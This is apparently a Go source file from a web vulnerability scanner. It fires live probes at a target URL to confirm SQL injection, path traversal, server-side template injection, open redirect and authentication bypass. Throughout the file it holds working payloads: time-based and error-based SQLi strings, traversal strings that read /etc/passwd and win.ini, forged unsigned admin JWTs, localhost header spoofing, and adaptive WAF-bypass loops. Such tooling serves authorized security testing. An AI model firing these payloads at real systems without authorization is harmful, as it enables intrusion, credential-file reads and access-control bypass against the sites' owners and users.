package validators

import (
	"context"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"regexp"
	"strings"
	"time"
)

var (
	sqliSleepSeconds    = 5
	sqliTimingThreshold = 4 * time.Second
	reSQLiSignature     = regexp.MustCompile(`(?i)(you have an error in your sql syntax|sqlstate\[|pg_query|unclosed quotation mark after the character string|ora-[0-9]{5}|sql command not properly ended|missing expression|sqlite3::|sqlite3\.operationalerror|unrecognized token|mysql_fetch|supplied argument is not a valid mysql|pymysql\.|psycopg2\.|pq:\s*syntax error|postgresql.*error|syntax error at or near|microsoft ole db provider|odbc sql server|sqlite error|db2 sql error|pdoexception|com\.mysql\.jdbc)`)
	reVolatileNoise     = regexp.MustCompile(`(?i)\b([0-9]{4}-[0-9]{2}-[0-9]{2}[T ][0-9]{2}:[0-9]{2}:[0-9]{2}(?:\.[0-9]+)?Z?|[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}|[0-9a-f]{16,}|[0-9]{5,})\b`)
	reSSTIStackHint     = regexp.MustCompile(`(?i)(jinja2\.exceptions|templatenotfound|undefinederror|twig\\error|freemarker\.core|thymeleaf|velocityexception|mako\.exceptions|actionview::template::error)`)
	reTraversalPasswd   = regexp.MustCompile(`root:x:0:0:|daemon:x:1:1:|\[extensions\]|\[boot loader\]|cm9vdDp4OjA6MD`)
	reMetaRedirect      = regexp.MustCompile(`(?is)<meta[^>]+http-equiv=["']?refresh["']?[^>]+url=([^"'>\s]+)`)
	reJSRedirect        = regexp.MustCompile(`(?is)(?:window\.location|location\.href|location\.replace)\s*(?:=|\()\s*["']([^"']+)`)
	reSoftAuthReject    = regexp.MustCompile(`(?i)("?(?:ok|success|authenticated|authorized)"?\s*:\s*false|"error"\s*:\s*"[^"]*(?:unauth|forbid|denied|login|token|expired|invalid)[^"]*"|<input[^>]+type=["']?password|\b(?:unauthorized|access\s+denied|please\s+log\s*in|authentication\s+required|invalid\s+token)\b)`)
)

func normalizeBodyForDiff(s string) string {
	cleaned := reVolatileNoise.ReplaceAllString(s, "#")
	return strings.Join(strings.Fields(cleaned), " ")
}

// RunSQLi performs error-based, quoted/unquoted boolean differential, UNION, NoSQL, and multi-DB timing SQLi checks.
func RunSQLi(ctx context.Context, client *http.Client, targetURL, param, token string, opts ...TargetSpec) *Result {
	spec := firstSpec(opts)
	var probes []ProbeResult
	_, baseBody, _, baseEl, _ := baselineForSpec(ctx, client, targetURL, spec)

	// 1. Error-based & UNION syntax probes
	baseHasErr := reSQLiSignature.MatchString(baseBody)
	baseHadTok := containsToken(baseBody, token)
	tokA, tokB := token, ""
	if len(token) >= 2 {
		tokA, tokB = token[:len(token)/2], token[len(token)/2:]
	}
	concatExpr := "'" + token + "'"
	if tokB != "" {
		concatExpr = "CONCAT('" + tokA + "','" + tokB + "')"
	}
	errPayloads := customPayloadsOf(spec, []string{
		"'", "\"", "`", "' OR '1'='1", "\" OR \"1\"=\"1",
		"1' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(" + concatExpr + ",0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- ",
		"' UNION SELECT NULL,NULL-- ",
		"' AND 1=CAST('" + token + "' AS INT)-- ",
	})
	wafBlockedSQLi := false
	rateLimitedSQLi := false
	for _, inj := range errPayloads {
		status, body, _, _, err := doSpecProbe(ctx, client, targetURL, param, inj, spec)
		if err != nil {
			probes = append(probes, ProbeResult{Name: "sqli_error", Injected: inj, Detail: "请求失败: " + err.Error()})
			continue
		}
		if status == http.StatusTooManyRequests {
			rateLimitedSQLi = true
		}
		if isWAFBlockStatus(status) {
			wafBlockedSQLi = true
		}
		evalTokenHit := !baseHadTok && containsToken(body, token) && !strings.Contains(body, inj) && !strings.Contains(body, url.QueryEscape(inj)) && !strings.Contains(body, "'"+token+"'")
		hit := (!baseHasErr && reSQLiSignature.MatchString(body) && !strings.Contains(body, inj)) || evalTokenHit
		probes = append(probes, ProbeResult{
			Name:     "sqli_error",
			Injected: inj,
			Hit:      hit,
			Detail:   verdictText(hit, "后端返回数据库语法报错或求值注入 token，确认 SQL 注入可行", "未触发数据库错误签名"),
		})
		if hit {
			return finalizeResultFlags(joinProbes("sqli", token, probes, ""), wafBlockedSQLi, rateLimitedSQLi)
		}
	}
	if wafBlockedSQLi {
		maxWaves := maxWaveCount(spec.AdaptiveWAFWaves, 1)
		seenSQLi := map[string]bool{}
		for wave := 0; wave < maxWaves; wave++ {
			for _, inj := range adaptiveWAFPayloadsWave("sqli", spec, token, "1", wave, seenSQLi) {
				st, body, _, _, err := doSpecProbe(ctx, client, targetURL, param, inj, spec)
				if err != nil {
					continue
				}
				if st == http.StatusTooManyRequests {
					rateLimitedSQLi = true
				}
				evalTokenHit := !baseHadTok && containsToken(body, token) && !strings.Contains(body, inj) && !strings.Contains(body, "'"+token+"'")
				hit := (!baseHasErr && reSQLiSignature.MatchString(body) && !strings.Contains(body, inj)) || evalTokenHit
				probes = append(probes, ProbeResult{
					Name: "sqli_waf_bypass", Injected: inj, Hit: hit,
					Detail: verdictText(hit, "WAF 自适应 SQLi 变体命中", "WAF 变体未命中"),
				})
				if hit {
					return finalizeResultFlags(joinProbes("sqli", token, probes, "WAF bypass SQLi confirmed"), wafBlockedSQLi, rateLimitedSQLi)
				}
			}
		}
	}

	// 2. Quoted & unquoted boolean differential check
	boolPairs := [][2]string{
		{"1 AND 1=1", "1 AND 1=2"},
		{"' AND '1'='1", "' AND '1'='2"},
		{"\" AND \"1\"=\"1", "\" AND \"1\"=\"2"},
	}
	for _, pair := range boolPairs {
		stT, bTrue, _, _, eT := doSpecProbe(ctx, client, targetURL, param, pair[0], spec)
		stF, bFalse, _, _, eF := doSpecProbe(ctx, client, targetURL, param, pair[1], spec)
		if stT == http.StatusTooManyRequests || stF == http.StatusTooManyRequests {
			rateLimitedSQLi = true
		}
		if isWAFBlockStatus(stT) || isWAFBlockStatus(stF) {
			wafBlockedSQLi = true
		}
		if eT == nil && eF == nil && !isWAFBlockStatus(stT) && !isWAFBlockStatus(stF) && stT != http.StatusTooManyRequests && stF != http.StatusTooManyRequests {
			normBase := normalizeBodyForDiff(baseBody)
			normTrue := normalizeBodyForDiff(bTrue)
			normFalse := normalizeBodyForDiff(bFalse)
			rawDiff := absDiff(len(bTrue), len(bFalse))
			normDiff := absDiff(len(normTrue), len(normFalse))
			baseClose := absDiff(len(normTrue), len(normBase)) <= 48 || normTrue == normBase
			hit := len(normBase) > 0 && baseClose && (normDiff >= 32 || (rawDiff >= 48 && absDiff(len(bTrue), len(baseBody)) <= 48)) && normTrue != normFalse
			if hit {
				// 2-of-2 replay verification to reject A/B tests, jitter, or transient blocks
				stT2, bTrue2, _, _, eT2 := doSpecProbe(ctx, client, targetURL, param, pair[0], spec)
				stF2, bFalse2, _, _, eF2 := doSpecProbe(ctx, client, targetURL, param, pair[1], spec)
				if eT2 != nil || eF2 != nil || isWAFBlockStatus(stT2) || isWAFBlockStatus(stF2) || stT2 == http.StatusTooManyRequests || stF2 == http.StatusTooManyRequests {
					hit = false
				} else {
					nt2, nf2 := normalizeBodyForDiff(bTrue2), normalizeBodyForDiff(bFalse2)
					hit = nt2 == normTrue && nf2 == normFalse
				}
			}
			probes = append(probes, ProbeResult{
				Name:     "sqli_boolean_diff",
				Injected: pair[0] + " vs " + pair[1],
				Hit:      hit,
				Detail:   verdictText(hit, "真假布尔条件 2/2 复测产生显著确定性结构响应差异", "真假条件无显著稳定响应差分"),
			})
			if hit {
				return finalizeResultFlags(joinProbes("sqli", token, probes, "boolean-based differential"), wafBlockedSQLi, rateLimitedSQLi)
			}
		}
	}

	// 2b. Query-syntax NoSQL operator differential ($ne vs $eq) on form/query params
	if strings.EqualFold(spec.ParamIn, "") || strings.EqualFold(spec.ParamIn, "query") || strings.EqualFold(spec.ParamIn, "form") {
		stT, bTrue, _, _, eT := doSpecProbe(ctx, client, targetURL, param+"[$ne]", "__artex_miss_"+token, spec)
		stF, bFalse, _, _, eF := doSpecProbe(ctx, client, targetURL, param+"[$eq]", "__artex_miss_"+token, spec)
		if stT == http.StatusTooManyRequests || stF == http.StatusTooManyRequests {
			rateLimitedSQLi = true
		}
		if eT == nil && eF == nil && stT >= 200 && stT < 300 {
			nt, nf := normalizeBodyForDiff(bTrue), normalizeBodyForDiff(bFalse)
			hit := len(nt) > 0 && nt != nf && (absDiff(len(nt), len(nf)) >= 32 || stT != stF)
			if hit {
				stT2, bTrue2, _, _, eT2 := doSpecProbe(ctx, client, targetURL, param+"[$ne]", "__artex_miss_"+token, spec)
				stF2, bFalse2, _, _, eF2 := doSpecProbe(ctx, client, targetURL, param+"[$eq]", "__artex_miss_"+token, spec)
				if eT2 != nil || eF2 != nil || stT2 < 200 || stT2 >= 300 || isWAFBlockStatus(stF2) || stF2 == http.StatusTooManyRequests {
					hit = false
				} else {
					hit = normalizeBodyForDiff(bTrue2) == nt && normalizeBodyForDiff(bFalse2) == nf
				}
			}
			probes = append(probes, ProbeResult{
				Name: "nosql_operator_diff", Injected: param + "[$ne] vs [$eq]", Hit: hit,
				Detail: verdictText(hit, "NoSQL 操作符 ($ne/$eq) 2/2 产生确定性查询差分", "NoSQL 操作符无稳定差分"),
			})
			if hit {
				return finalizeResultFlags(joinProbes("sqli", token, probes, "nosql operator differential"), wafBlockedSQLi, rateLimitedSQLi)
			}
		}
	}

	// 3. Multi-DB Time-based blind differential check (MySQL, PostgreSQL, MSSQL, Oracle, SQLite) + statistical verification
	sec := itoa(sqliSleepSeconds)
	timePayloads := []string{
		"' OR SLEEP(" + sec + ")-- ",
		"\" OR SLEEP(" + sec + ")-- ",
		"1 AND SLEEP(" + sec + ")",
		"';SELECT PG_SLEEP(" + sec + ")--",
		"1;WAITFOR DELAY '0:0:" + sec + "'--",
		"' WAITFOR DELAY '0:0:" + sec + "'--",
		"' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a'," + sec + ")--",
		"' AND 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(100000000/2))))--",
	}
	for _, inj := range timePayloads {
		st, _, _, el, err := doSpecProbe(ctx, client, targetURL, param, inj, spec)
		if err != nil {
			continue
		}
		if st == http.StatusTooManyRequests {
			rateLimitedSQLi = true
		}
		if isWAFBlockStatus(st) {
			wafBlockedSQLi = true
		}
		hit, statDetail := verifyTimingStatistical(ctx, client, targetURL, param, inj, baseEl, el, sqliTimingThreshold, spec)
		probes = append(probes, ProbeResult{
			Name:     "sqli_timing",
			Injected: inj,
			Hit:      hit,
			Detail:   verdictText(hit, statDetail, "未观测到稳定时间盲注延迟"),
		})
		if hit {
			return finalizeResultFlags(joinProbes("sqli", token, probes, "time-based blind"), wafBlockedSQLi, rateLimitedSQLi)
		}
	}
	return finalizeResultFlags(joinProbes("sqli", token, probes, ""), wafBlockedSQLi, rateLimitedSQLi)
}

// RunTraversal checks path traversal / arbitrary file read probes preserving raw encodings.
func RunTraversal(ctx context.Context, client *http.Client, targetURL, param, token string, opts ...TargetSpec) *Result {
	spec := firstSpec(opts)
	spec.RawQueryPreserve = true
	var probes []ProbeResult
	_, baseBody, _, _, _ := baselineForSpec(ctx, client, targetURL, spec)
	if reTraversalPasswd.MatchString(baseBody) {
		return &Result{Class: "traversal", Verdict: VerdictFail, Token: token, Note: "基线已含目标特征串，无法归因为目录穿越"}
	}
	defaults := []string{
		"../../../../../../etc/passwd",
		"../../../../../../../../etc/passwd",
		"..%2f..%2f..%2f..%2fetc%2fpasswd",
		"..%252f..%252f..%252f..%252fetc%252fpasswd",
		"..%c0%af..%c0%af..%c0%afetc/passwd",
		"..;/..;/..;/etc/passwd",
		"....//....//....//etc/passwd",
		"../../../../etc/passwd%00",
		"php://filter/convert.base64-encode/resource=/etc/passwd",
		"..\\..\\..\\..\\windows\\win.ini",
		"..\\..\\..\\..\\..\\boot.ini",
	}
	wafBlocked := false
	rateLimited := false
	for _, inj := range customPayloadsOf(spec, defaults) {
		st, body, _, _, err := doSpecProbe(ctx, client, targetURL, param, inj, spec)
		if err != nil {
			continue
		}
		if st == http.StatusTooManyRequests {
			rateLimited = true
		}
		if isWAFBlockStatus(st) {
			wafBlocked = true
		}
		hit := reTraversalPasswd.MatchString(body)
		probes = append(probes, ProbeResult{
			Name:     "path_traversal_read",
			Injected: inj,
			Hit:      hit,
			Detail:   verdictText(hit, "成功读取系统敏感文件签名（/etc/passwd、win.ini 或 php://filter base64）", "未命中文件内容签名"),
		})
		if hit {
			return finalizeResultFlags(joinProbes("traversal", token, probes, ""), wafBlocked, rateLimited)
		}
	}
	if wafBlocked {
		maxWaves := maxWaveCount(spec.AdaptiveWAFWaves, 1)
		seenTrav := map[string]bool{}
		for wave := 0; wave < maxWaves; wave++ {
			for _, inj := range adaptiveWAFPayloadsWave("traversal", spec, token, "/etc/passwd", wave, seenTrav) {
				st, body, _, _, err := doSpecProbe(ctx, client, targetURL, param, inj, spec)
				if err != nil {
					continue
				}
				if st == http.StatusTooManyRequests {
					rateLimited = true
				}
				hit := reTraversalPasswd.MatchString(body)
				probes = append(probes, ProbeResult{
					Name: "path_traversal_waf_bypass", Injected: inj, Hit: hit,
					Detail: verdictText(hit, "WAF 自适应路径穿越变体成功读取敏感文件", "WAF 变体未命中"),
				})
				if hit {
					return finalizeResultFlags(joinProbes("traversal", token, probes, "WAF bypass path traversal confirmed"), wafBlocked, rateLimited)
				}
			}
		}
	}
	return finalizeResultFlags(joinProbes("traversal", token, probes, ""), wafBlocked, rateLimited)
}

// RunSSTI tests dynamic nonce arithmetic and engine-distinct template expressions.
func RunSSTI(ctx context.Context, client *http.Client, targetURL, param, token string, opts ...TargetSpec) *Result {
	spec := firstSpec(opts)
	var probes []ProbeResult
	_, baseBody, _, _, _ := baselineForSpec(ctx, client, targetURL, spec)
	a, b := 313, 419
	for i := 0; i < len(token); i++ {
		if i%2 == 0 {
			a += int(token[i])
		} else {
			b += int(token[i])
		}
	}
	prod := itoa(a * b)
	expr := itoa(a) + "*" + itoa(b)
	if strings.Contains(baseBody, prod) || strings.Contains(baseBody, "9801547") || strings.Contains(baseBody, "7777777") {
		return &Result{Class: "ssti", Verdict: VerdictFail, Token: token, Note: "基线页面已含算术特征串，跳过"}
	}
	defaults := []string{
		"{{" + expr + "}}",
		"${" + expr + "}",
		"<%= " + expr + " %>",
		"#{" + expr + "}",
		"{" + expr + "}",
		"*{" + expr + "}",
		"{{7*'7'}}",
	}
	wafBlocked := false
	rateLimited := false
	for _, inj := range customPayloadsOf(spec, defaults) {
		st, body, _, _, err := doSpecProbe(ctx, client, targetURL, param, inj, spec)
		if err != nil {
			continue
		}
		if st == http.StatusTooManyRequests {
			rateLimited = true
		}
		if isWAFBlockStatus(st) {
			wafBlocked = true
		}
		hit := (strings.Contains(body, prod) || strings.Contains(body, "9801547") || strings.Contains(body, "7777777")) && !strings.Contains(body, inj)
		stackHint := !hit && !reSSTIStackHint.MatchString(baseBody) && reSSTIStackHint.MatchString(body)
		detailMsg := verdictText(hit, "服务端动态计算并回显模板算术求值结果 ("+expr+"="+prod+")", "表达式未被求值")
		if stackHint {
			detailMsg = "模板引擎异常堆栈暴露 (" + inj + ")——建议补测语言定制 SSTI Payload"
		}
		probes = append(probes, ProbeResult{
			Name:     "ssti_eval",
			Injected: inj,
			Hit:      hit,
			Detail:   detailMsg,
		})
		if hit {
			return finalizeResultFlags(joinProbes("ssti", token, probes, ""), wafBlocked, rateLimited)
		}
	}
	if wafBlocked {
		maxWaves := maxWaveCount(spec.AdaptiveWAFWaves, 1)
		seenSSTI := map[string]bool{}
		for wave := 0; wave < maxWaves; wave++ {
			for _, inj := range adaptiveWAFPayloadsWave("ssti", spec, token, expr, wave, seenSSTI) {
				st, body, _, _, err := doSpecProbe(ctx, client, targetURL, param, inj, spec)
				if err != nil {
					continue
				}
				if st == http.StatusTooManyRequests {
					rateLimited = true
				}
				hit := (strings.Contains(body, prod) || strings.Contains(body, "9801547") || strings.Contains(body, "7777777")) && !strings.Contains(body, inj)
				probes = append(probes, ProbeResult{
					Name: "ssti_waf_bypass", Injected: inj, Hit: hit,
					Detail: verdictText(hit, "WAF 自适应 SSTI 变体求值命中", "WAF 变体未命中"),
				})
				if hit {
					return finalizeResultFlags(joinProbes("ssti", token, probes, "WAF bypass SSTI confirmed"), wafBlocked, rateLimited)
				}
			}
		}
	}
	return finalizeResultFlags(joinProbes("ssti", token, probes, ""), wafBlocked, rateLimited)
}

// RunOpenRedirect checks Location, Refresh headers, meta refresh tags, and JS location sinks (without following redirects).
func RunOpenRedirect(ctx context.Context, client *http.Client, targetURL, param, token string, opts ...TargetSpec) *Result {
	spec := firstSpec(opts)
	var probes []ProbeResult
	noRedir := *client
	noRedir.CheckRedirect = func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }
	canaryHost := "validator-" + token + ".example.invalid"
	uParsed, _ := url.Parse(targetURL)
	baseHost := "target.local"
	if uParsed != nil && uParsed.Hostname() != "" {
		baseHost = uParsed.Hostname()
	}
	defaults := []string{
		"https://" + canaryHost + "/cb",
		"//" + canaryHost + "/cb",
		"/\\" + canaryHost,
		"https://" + baseHost + "@" + canaryHost + "/cb",
		"https:" + canaryHost,
	}
	checkRedirectMatch := func(rawTarget string) bool {
		rawTarget = strings.TrimSpace(rawTarget)
		if rawTarget == "" {
			return false
		}
		if strings.HasPrefix(rawTarget, "/\\") {
			rawTarget = "https://" + strings.TrimPrefix(rawTarget, "/\\")
		}
		parsed, perr := url.Parse(rawTarget)
		return perr == nil && strings.EqualFold(parsed.Hostname(), canaryHost)
	}
	wafBlocked := false
	rateLimited := false
	for _, inj := range customPayloadsOf(spec, defaults) {
		st, body, hdr, _, derr := doSpecProbe(ctx, &noRedir, targetURL, param, inj, spec)
		if derr != nil {
			continue
		}
		if st == http.StatusTooManyRequests {
			rateLimited = true
		}
		if isWAFBlockStatus(st) {
			wafBlocked = true
		}
		loc := hdr.Get("Location")
		refresh := hdr.Get("Refresh")
		hit := checkRedirectMatch(loc)
		if !hit && strings.Contains(strings.ToLower(refresh), "url=") {
			parts := strings.SplitN(strings.ToLower(refresh), "url=", 2)
			if len(parts) == 2 {
				hit = checkRedirectMatch(parts[1])
			}
		}
		if !hit {
			if m := reMetaRedirect.FindStringSubmatch(body); len(m) >= 2 && checkRedirectMatch(m[1]) {
				hit = true
			} else if jm := reJSRedirect.FindStringSubmatch(body); len(jm) >= 2 && checkRedirectMatch(jm[1]) {
				hit = true
			}
		}
		probes = append(probes, ProbeResult{
			Name:     "open_redirect_location",
			Injected: inj,
			Hit:      hit,
			Detail:   verdictText(hit, "响应重定向目标跳转到外部可控域名 "+canaryHost, "重定向目标未受控制"),
		})
		if hit {
			return finalizeResultFlags(joinProbes("open_redirect", token, probes, ""), wafBlocked, rateLimited)
		}
	}
	if wafBlocked {
		seenRedir := map[string]bool{}
		candidates := []string{
			"https:%2f%2f" + canaryHost + "/cb",
			"https://" + canaryHost + "%2f." + baseHost,
			"//" + canaryHost + "%00." + baseHost,
		}
		for _, c := range candidates {
			seenRedir[c] = true
		}
		maxWaves := maxWaveCount(spec.AdaptiveWAFWaves, 1)
		for wave := 0; wave < maxWaves; wave++ {
			for _, av := range adaptiveWAFPayloadsWave("redirect", spec, token, "https://"+canaryHost+"/cb", wave, seenRedir) {
				candidates = append(candidates, av)
			}
		}
		for _, inj := range candidates {
			st, _, hdr, _, derr := doSpecProbe(ctx, &noRedir, targetURL, param, inj, spec)
			if derr != nil || hdr == nil {
				continue
			}
			if st == http.StatusTooManyRequests {
				rateLimited = true
			}
			hit := checkRedirectMatch(hdr.Get("Location"))
			probes = append(probes, ProbeResult{
				Name: "open_redirect_waf_bypass", Injected: inj, Hit: hit,
				Detail: verdictText(hit, "WAF 绕过重定向跳转外部域名 "+canaryHost, "WAF 变体未命中"),
			})
			if hit {
				return finalizeResultFlags(joinProbes("open_redirect", token, probes, "WAF bypass open redirect confirmed"), wafBlocked, rateLimited)
			}
		}
	}
	return finalizeResultFlags(joinProbes("open_redirect", token, probes, ""), wafBlocked, rateLimited)
}

// RunAuthBypass probes unauthenticated access, unsigned JWT alg=none/None/NONE forgery,
// header override spoofing (X-Original-URL/X-Rewrite-URL/X-Forwarded-For), and path normalization bypasses.
func RunAuthBypass(ctx context.Context, client *http.Client, targetURL, param, token string, opts ...TargetSpec) *Result {
	spec := firstSpec(opts)
	var probes []ProbeResult
	method := strings.ToUpper(strings.TrimSpace(spec.Method))
	if method == "" {
		method = http.MethodGet
	}
	ctx2, cancel := context.WithTimeout(ctx, 15*time.Second)
	defer cancel()
	req, err := http.NewRequestWithContext(ctx2, method, targetURL, nil)
	if err != nil {
		return &Result{Class: "auth_bypass", Verdict: VerdictFail, Token: token, Note: err.Error()}
	}
	resp, derr := client.Do(req)
	if derr != nil {
		return joinProbes("auth_bypass", token, probes, derr.Error())
	}
	baseCode := resp.StatusCode
	baseBytes, _ := io.ReadAll(io.LimitReader(resp.Body, 32*1024))
	_ = resp.Body.Close()
	baseBody := string(baseBytes)
	isAuthBypassHTTPProof := func(r *http.Response, probeMethod string) bool {
		if r == nil || r.StatusCode < 200 || r.StatusCode >= 300 {
			return false
		}
		b, _ := io.ReadAll(io.LimitReader(r.Body, 32*1024))
		body := string(b)
		if strings.EqualFold(probeMethod, http.MethodOptions) && len(strings.TrimSpace(body)) == 0 {
			return false
		}
		if reSoftAuthReject.MatchString(body) {
			return false
		}
		if len(strings.TrimSpace(baseBody)) > 0 && normalizeBodyForDiff(body) == normalizeBodyForDiff(baseBody) {
			return false
		}
		return true
	}
	if baseCode == http.StatusTooManyRequests {
		return finalizeResultFlags(joinProbes("auth_bypass", token, probes, "基准请求触发 429 限流，建议降速或轮换代理后复测"), true, true)
	}
	if baseCode != http.StatusUnauthorized && baseCode != http.StatusForbidden {
		return joinProbes("auth_bypass", token, probes, "基准请求非 401/403，需多角色差异验证请配合 web_test_auth_matrix")
	}
	wafBlockedAuth := false
	rateLimitedAuth := false
	trackAuthStatus := func(code int) {
		if code == http.StatusTooManyRequests {
			rateLimitedAuth = true
		}
		if isWAFBlockStatus(code) {
			wafBlockedAuth = true
		}
	}

	// 1. Unsigned JWT alg=none variants (Bearer + Cookie)
	noneTokens := []struct {
		label string
		jwt   string
	}{
		{"jwt_alg_none", "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiIsImlzX2FkbWluIjp0cnVlfQ."},
		{"jwt_alg_None", "eyJhbGciOiJOb25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9."},
	}
	for _, nt := range noneTokens {
		r2, _ := http.NewRequestWithContext(ctx, method, targetURL, nil)
		if r2 == nil {
			continue
		}
		r2.Header.Set("Authorization", "Bearer "+nt.jwt)
		resp2, err2 := client.Do(r2)
		if err2 == nil {
			trackAuthStatus(resp2.StatusCode)
			hit := isAuthBypassHTTPProof(resp2, method)
			_ = resp2.Body.Close()
			probes = append(probes, ProbeResult{
				Name: nt.label, Injected: "Authorization: Bearer <" + nt.label + ">", Hit: hit,
				Detail: verdictText(hit, "401/403 端点接受未签名 JWT 返回 2xx", "服务端拒绝未签名 JWT"),
			})
			if hit {
				return finalizeResultFlags(joinProbes("auth_bypass", token, probes, nt.label+" accepted"), wafBlockedAuth, rateLimitedAuth)
			}
		}
		// Cookie-carried JWT alg=none forgery
		rCookie, _ := http.NewRequestWithContext(ctx, method, targetURL, nil)
		if rCookie != nil {
			rCookie.Header.Set("Cookie", fmt.Sprintf("token=%s; session=%s; jwt=%s", nt.jwt, nt.jwt, nt.jwt))
			if respC, errC := client.Do(rCookie); errC == nil {
				trackAuthStatus(respC.StatusCode)
				hitC := isAuthBypassHTTPProof(respC, method)
				_ = respC.Body.Close()
				probes = append(probes, ProbeResult{
					Name: nt.label + "_cookie", Injected: "Cookie: jwt=<" + nt.label + ">", Hit: hitC,
					Detail: verdictText(hitC, "Cookie 携带未签名 JWT 绕过 401/403", "Cookie 未接受未签名 JWT"),
				})
				if hitC {
					return finalizeResultFlags(joinProbes("auth_bypass", token, probes, nt.label+" cookie accepted"), wafBlockedAuth, rateLimitedAuth)
				}
			}
		}
	}

	// 2. Proxy / URL override header bypasses & localhost IP spoofing
	uParsed, _ := url.Parse(targetURL)
	targetPath := "/"
	if uParsed != nil && uParsed.Path != "" {
		targetPath = uParsed.Path
	}
	bypassHdrs := []struct {
		name string
		hdr  string
		val  string
		url  string
	}{
		{"x_original_url", "X-Original-URL", targetPath, targetURL},
		{"x_rewrite_url", "X-Rewrite-URL", targetPath, targetURL},
		{"x_forwarded_for", "X-Forwarded-For", "127.0.0.1", targetURL},
		{"x_real_ip", "X-Real-IP", "127.0.0.1", targetURL},
		{"x_custom_ip_auth", "X-Custom-IP-Authorization", "127.0.0.1", targetURL},
	}
	for _, bh := range bypassHdrs {
		r2, _ := http.NewRequestWithContext(ctx, method, bh.url, nil)
		if r2 == nil {
			continue
		}
		r2.Header.Set(bh.hdr, bh.val)
		resp2, err2 := client.Do(r2)
		if err2 == nil {
			trackAuthStatus(resp2.StatusCode)
			hit := isAuthBypassHTTPProof(resp2, method)
			_ = resp2.Body.Close()
			probes = append(probes, ProbeResult{
				Name: bh.name, Injected: bh.hdr + ": " + bh.val, Hit: hit,
				Detail: verdictText(hit, "头部伪造 "+bh.hdr+" 成功绕过 401/403", "头部伪造未绕过"),
			})
			if hit {
				return finalizeResultFlags(joinProbes("auth_bypass", token, probes, "header override auth bypass: "+bh.hdr), wafBlockedAuth, rateLimitedAuth)
			}
		}
	}

	// 3. Path normalization semicolon/dot tricks + HTTP verb tampering
	if uParsed != nil && targetPath != "/" {
		for _, normPath := range []string{
			strings.TrimRight(targetPath, "/") + "/..;" + targetPath,
			"/%2e" + targetPath,
			strings.TrimRight(targetPath, "/") + ";.js",
		} {
			normURL := *uParsed
			normURL.Path = normPath
			r2, _ := http.NewRequestWithContext(ctx, method, normURL.String(), nil)
			if r2 != nil {
				if resp2, err2 := client.Do(r2); err2 == nil {
					trackAuthStatus(resp2.StatusCode)
					hit := isAuthBypassHTTPProof(resp2, method)
					_ = resp2.Body.Close()
					probes = append(probes, ProbeResult{
						Name: "path_norm_bypass", Injected: normURL.Path, Hit: hit,
						Detail: verdictText(hit, "路径归一化解析差异绕过鉴权", "路径解析差异未绕过"),
					})
					if hit {
						return finalizeResultFlags(joinProbes("auth_bypass", token, probes, "path normalization bypass: "+normPath), wafBlockedAuth, rateLimitedAuth)
					}
				}
			}
		}
	}
	if method != http.MethodHead && method != http.MethodOptions {
		for _, verb := range []string{http.MethodPost, http.MethodPut, http.MethodPatch, http.MethodOptions} {
			r2, _ := http.NewRequestWithContext(ctx, verb, targetURL, nil)
			if r2 != nil {
				if resp2, err2 := client.Do(r2); err2 == nil {
					trackAuthStatus(resp2.StatusCode)
					hit := isAuthBypassHTTPProof(resp2, verb)
					_ = resp2.Body.Close()
					probes = append(probes, ProbeResult{
						Name: "verb_tampering", Injected: verb, Hit: hit,
						Detail: verdictText(hit, "HTTP 方法篡改 "+verb+" 绕过鉴权返回 2xx", "方法篡改未绕过"),
					})
					if hit {
						return finalizeResultFlags(joinProbes("auth_bypass", token, probes, "http verb tampering bypass: "+verb), wafBlockedAuth, rateLimitedAuth)
					}
				}
			}
		}
	}
	if len(spec.CustomPayloads) > 0 {
		for _, tok := range spec.CustomPayloads {
			r2, _ := http.NewRequestWithContext(ctx, method, targetURL, nil)
			if r2 == nil {
				continue
			}
			r2.Header.Set("Authorization", "Bearer "+strings.TrimPrefix(tok, "Bearer "))
			if resp2, err2 := client.Do(r2); err2 == nil {
				trackAuthStatus(resp2.StatusCode)
				hit := isAuthBypassHTTPProof(resp2, method)
				_ = resp2.Body.Close()
				probes = append(probes, ProbeResult{
					Name: "custom_auth_bypass", Injected: tok, Hit: hit,
					Detail: verdictText(hit, "自定义认证绕过载荷返回 2xx", "未绕过"),
				})
				if hit {
					return finalizeResultFlags(joinProbes("auth_bypass", token, probes, "custom payload auth bypass"), wafBlockedAuth, rateLimitedAuth)
				}
			}
		}
	}
	// Adaptive path normalization + X-HTTP-Method-Override if WAF/ACL still returning 403/406
	if baseCode == http.StatusForbidden || baseCode == http.StatusNotAcceptable {
		for _, altVerb := range []string{"GET", "POST", "PUT", "PATCH"} {
			r2, _ := http.NewRequestWithContext(ctx, http.MethodPost, targetURL, nil)
			if r2 != nil {
				r2.Header.Set("X-HTTP-Method-Override", altVerb)
				r2.Header.Set("X-Originating-IP", "127.0.0.1")
				if resp2, err2 := client.Do(r2); err2 == nil {
					trackAuthStatus(resp2.StatusCode)
					hit := isAuthBypassHTTPProof(resp2, http.MethodPost)
					_ = resp2.Body.Close()
					probes = append(probes, ProbeResult{
						Name: "waf_acl_override_" + altVerb, Injected: "X-HTTP-Method-Override: " + altVerb, Hit: hit,
						Detail: verdictText(hit, "WAF/ACL 方法覆写绕过成功", "未绕过"),
					})
					if hit {
						return finalizeResultFlags(joinProbes("auth_bypass", token, probes, "WAF ACL override auth bypass"), wafBlockedAuth, rateLimitedAuth)
					}
				}
			}
		}
	}
	return finalizeResultFlags(joinProbes("auth_bypass", token, probes, "需多角色差异验证请配合 web_test_auth_matrix"), wafBlockedAuth, rateLimitedAuth)
}

func absDiff(a, b int) int {
	if a > b {
		return a - b
	}
	return b - a
}
